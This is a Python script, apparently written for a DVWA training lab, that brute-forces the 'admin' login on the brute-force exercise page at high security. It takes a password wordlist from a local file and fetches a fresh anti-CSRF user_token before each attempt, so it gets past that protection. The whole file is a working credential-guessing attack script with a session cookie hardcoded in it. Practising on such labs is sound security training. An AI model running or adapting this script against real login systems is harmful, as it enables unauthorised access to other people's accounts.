import requests
import re

BASE_URL = ""
s = requests.Session()

# ========= 这里替换成你浏览器DVWA的Cookie =========
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Cookie": "PHPSESSID=54363f9d5d342930a261f34f500f4b87; security=high"
}

def get_token(html):
    # 兼容单引号/双引号的user_token
    match = re.search(r'name=[\'"]user_token[\'"].*?value=[\'"](\w+)[\'"]', html, re.S)
    if match:
        return match.group(1)
    else:
        print("❌ 未找到user_token！完整页面源码：")
        print(html)
        exit()

# ===================== 爆破函数 =====================
def brute(username, password):
    # High模式：每次尝试密码前，先GET页面拿全新token
    page = s.get(f"{BASE_URL}/vulnerabilities/brute/", headers=HEADERS)
    token = get_token(page.text)
    # GET提交参数
    res = s.get(f"{BASE_URL}/vulnerabilities/brute/", params={
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": token
    }, headers=HEADERS)
    if "Welcome to the password protected area" in res.text:
        print(f"✅成功！username={username}, password={password}")
        return True
    print(f"❌失败：{username}/{password}")
    return False

# ========== 读取密码字典循环爆破 ==========
with open(r"D:\GFSJ\Text\password dictionary.txt", "r", encoding="utf-8") as f:
    for line in f:
        pwd = line.strip()
        if not pwd:
            continue
        if brute("admin", pwd):
            break
